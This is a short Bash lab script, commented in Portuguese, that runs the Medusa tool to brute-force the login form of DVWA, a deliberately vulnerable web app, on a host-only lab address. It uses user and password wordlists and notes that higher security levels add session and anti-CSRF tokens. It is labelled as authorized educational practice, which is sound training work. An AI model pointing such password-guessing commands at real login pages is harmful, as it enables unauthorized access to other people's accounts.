#!/usr/bin/env bash
# 03 - Força bruta no formulário de login do DVWA com Medusa
# Uso: ./03_bruteforce_dvwa.sh [IP_DO_ALVO]
# Laboratório controlado e autorizado (VirtualBox host-only) — uso educacional.
#
# OBS (honestidade): no DVWA nível Low este fluxo costuma funcionar direto.
# Em Medium/High o login usa cookie de sessão (PHPSESSID) + token anti-CSRF
# (user_token), que precisam ser capturados e tratados (Burp/Hydra/script).

set -euo pipefail
TARGET="${1:-192.168.56.101}"
USERS="$(dirname "$0")/../wordlists/usuarios.txt"
PASS="$(dirname "$0")/../wordlists/senhas.txt"

echo "[*] Medusa -> DVWA (HTTP form) em $TARGET/dvwa/login.php"
medusa -h "$TARGET" -U "$USERS" -P "$PASS" \
  -M http -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" -t 6
